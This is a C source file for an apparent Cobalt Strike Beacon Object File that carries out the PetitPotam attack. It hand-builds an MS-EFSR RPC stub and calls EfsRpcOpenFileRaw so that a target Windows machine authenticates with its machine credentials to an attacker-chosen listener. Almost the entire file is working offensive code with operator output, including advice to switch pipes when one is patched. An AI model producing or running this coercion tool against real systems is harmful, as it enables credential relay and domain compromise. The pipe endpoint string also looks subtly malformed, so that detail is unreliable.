/*
 * bof-petitpotam <target> <listener> [pipe]
 *
 * MS-EFSR coercion: call EfsRpcOpenFileRaw (opnum 0) on the target with a UNC
 * path pointing at the listener.  The Encrypting File System RPC server opens
 * the path with its machine credentials, giving the listener an SMB (or
 * WebDAV) authentication from the target.
 *
 * The MIDL/NDR descriptor for this one method is embedded below, so no
 * generated client stub or extra DLL is required.  Only NDR32 is advertised.
 *
 * Common pipes: lsarpc (default), samr, netlogon, efsrpc.  Current credentials
 * are used for the RPC/SMB connection; no authentication is required on many
 * domain controllers for EFSRPC.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

/* MS-EFSR: c681d488-d850-11d0-8c52-00c04fd90f7e v1.0 */
static const RPC_SYNTAX_IDENTIFIER efs_ndr32 =
    {{0x8A885D04,0x1CEB,0x11C9,{0x9F,0xE8,0x08,0x00,0x2B,0x10,0x48,0x60}},{2,0}};

/* EfsRpcOpenFileRaw([in] handle, [out] void **ctx, [in,string] wchar*, [in] long) */
static const unsigned char efs_proc_fmt[] = {
    0x00, 0x48,
    0x00, 0x00, 0x00, 0x00,
    0x00, 0x00,              /* method 0 */
    0x28, 0x00,
    0x32, 0x00,
    0x00, 0x00,
    0x08, 0x00,
    0x20, 0x00,
    0x46, 0x04,
    0x0a, 0x01,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x10, 0x01, 0x08, 0x00, 0x06, 0x00,  /* pContext */
    0x0b, 0x01, 0x10, 0x00, 0x0c, 0x00,  /* FileName */
    0x48, 0x00, 0x18, 0x00, 0x08, 0x00,  /* Flags */
    0x70, 0x00, 0x20, 0x00, 0x08, 0x00,  /* return */
    0x00
};

static const unsigned char efs_type_fmt[] = {
    0x00, 0x00,
    0x11, 0x00, 0x02, 0x00,        /* FC_RP -> 6 */
    0x30, 0xa0, 0x00, 0x00,        /* FC_BIND_CONTEXT */
    0x11, 0x08,                    /* FC_RP [simple_pointer] */
    0x25, 0x5c,                    /* FC_C_WSTRING */
    0x00
};

static MIDL_STUB_DESC efs_stub;
static RPC_CLIENT_INTERFACE efs_iface;

static void *__RPC_API efs_alloc(size_t n)
{
    return KERNEL32$VirtualAlloc(NULL, n, MEM_COMMIT | MEM_RESERVE,
                                 PAGE_READWRITE);
}

static void __RPC_API efs_free(void *p)
{
    if (p) KERNEL32$VirtualFree(p, 0, MEM_RELEASE);
}

static void efs_init(void)
{
    bof_memzero(&efs_stub, sizeof(efs_stub));
    bof_memzero(&efs_iface, sizeof(efs_iface));

    efs_iface.Length = sizeof(efs_iface);
    efs_iface.InterfaceId.SyntaxGUID.Data1 = 0xc681d488;
    efs_iface.InterfaceId.SyntaxGUID.Data2 = 0xd850;
    efs_iface.InterfaceId.SyntaxGUID.Data3 = 0x11d0;
    efs_iface.InterfaceId.SyntaxGUID.Data4[0] = 0x8c;
    efs_iface.InterfaceId.SyntaxGUID.Data4[1] = 0x52;
    efs_iface.InterfaceId.SyntaxGUID.Data4[2] = 0x00;
    efs_iface.InterfaceId.SyntaxGUID.Data4[3] = 0xc0;
    efs_iface.InterfaceId.SyntaxGUID.Data4[4] = 0x4f;
    efs_iface.InterfaceId.SyntaxGUID.Data4[5] = 0xd9;
    efs_iface.InterfaceId.SyntaxGUID.Data4[6] = 0x0f;
    efs_iface.InterfaceId.SyntaxGUID.Data4[7] = 0x7e;
    efs_iface.InterfaceId.SyntaxVersion.MajorVersion = 1;
    efs_iface.InterfaceId.SyntaxVersion.MinorVersion = 0;
    efs_iface.TransferSyntax = efs_ndr32;
    efs_iface.InterpreterInfo = NULL;
    efs_iface.Flags = 0;

    efs_stub.RpcInterfaceInformation = &efs_iface;
    efs_stub.pfnAllocate = efs_alloc;
    efs_stub.pfnFree = efs_free;
    efs_stub.pFormatTypes = efs_type_fmt;
    efs_stub.fCheckBounds = 1;
    efs_stub.Version = 0x50002;
    efs_stub.MIDLVersion = 0x50200ca;
    efs_stub.mFlags = 1;
}

static long efs_open_raw(RPC_BINDING_HANDLE binding, const wchar_t *path)
{
    CLIENT_CALL_RETURN ret;
    void *ctx = NULL;

    ret = RPCRT4$NdrClientCall2(&efs_stub, (PFORMAT_STRING)efs_proc_fmt,
                               binding, &ctx, (wchar_t *)path, (long)0);
    return (long)ret.Simple;
}

void go(char *args, int alen)
{
    datap parser;
    char *target, *listener, *pipearg = "lsarpc";
    int tlen = 0, llen = 0, plen = 0;
    char unc[1024], bindingstr[1024];
    wchar_t wpath[1024];
    RPC_CSTR binding = NULL;
    RPC_BINDING_HANDLE bh = NULL;
    RPC_STATUS rs;
    long st;

    BeaconDataParse(&parser, args, alen);
    target   = BeaconDataExtract(&parser, &tlen);
    listener = BeaconDataExtract(&parser, &llen);
    pipearg  = BeaconDataExtract(&parser, &plen);

    if (!target || !target[0] || !listener || !listener[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: petitpotam <target> <listener> [pipe]\n");
        return;
    }
    if (!pipearg || !pipearg[0]) pipearg = "lsarpc";

    /* The coercion path must be a UNC path the target will try to open. */
    bof_strncpy(unc, "\\\\", sizeof(unc));
    bof_strncat(unc, listener, sizeof(unc) - bof_strlen(unc) - 1);
    bof_strncat(unc, "\\share\\trigger", sizeof(unc) - bof_strlen(unc) - 1);
    if (bof_a2w(unc, wpath, 1024) <= 0) {
        bof_error_text("listener", "listener name is too long");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ PetitPotam / EFSRPC ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target   : %s\n", target);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] listener : %s\n", unc);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] pipe     : %s\n", pipearg);

    bof_strncpy(bindingstr, "\\\\", sizeof(bindingstr));
    bof_strncat(bindingstr, "\\pipe\\", sizeof(bindingstr) - bof_strlen(bindingstr) - 1);
    bof_strncat(bindingstr, pipearg, sizeof(bindingstr) - bof_strlen(bindingstr) - 1);

    rs = RPCRT4$RpcStringBindingComposeA(NULL, (RPC_CSTR)"ncacn_np",
                                         (RPC_CSTR)target, (RPC_CSTR)bindingstr,
                                         NULL, &binding);
    if (rs != RPC_S_OK) {
        bof_error_rpc("RpcStringBindingCompose(ncacn_np)", rs,
                      "cannot build the EFSRPC binding");
        bof_error_context("target", target);
        return;
    }
    rs = RPCRT4$RpcBindingFromStringBindingA(binding, &bh);
    RPCRT4$RpcStringFreeA(&binding);
    if (rs != RPC_S_OK || !bh) {
        bof_error_rpc("RpcBindingFromStringBinding(EFSRPC)", rs,
                      "SMB/RPC to the target failed; check port 445 and credentials");
        bof_error_context("pipe", bindingstr);
        return;
    }

    efs_init();
    st = efs_open_raw(bh, wpath);
    if (st == 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] EfsRpcOpenFileRaw returned ERROR_SUCCESS\n");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] EfsRpcOpenFileRaw returned 0x%08lx\n",
                     (unsigned long)st);
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] a response was received: watch the listener for an SMB "
                 "authentication from %s\n", target);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] also try pipes samr, netlogon and efsrpc if lsarpc is patched\n");

    RPCRT4$RpcBindingFree(&bh);
}
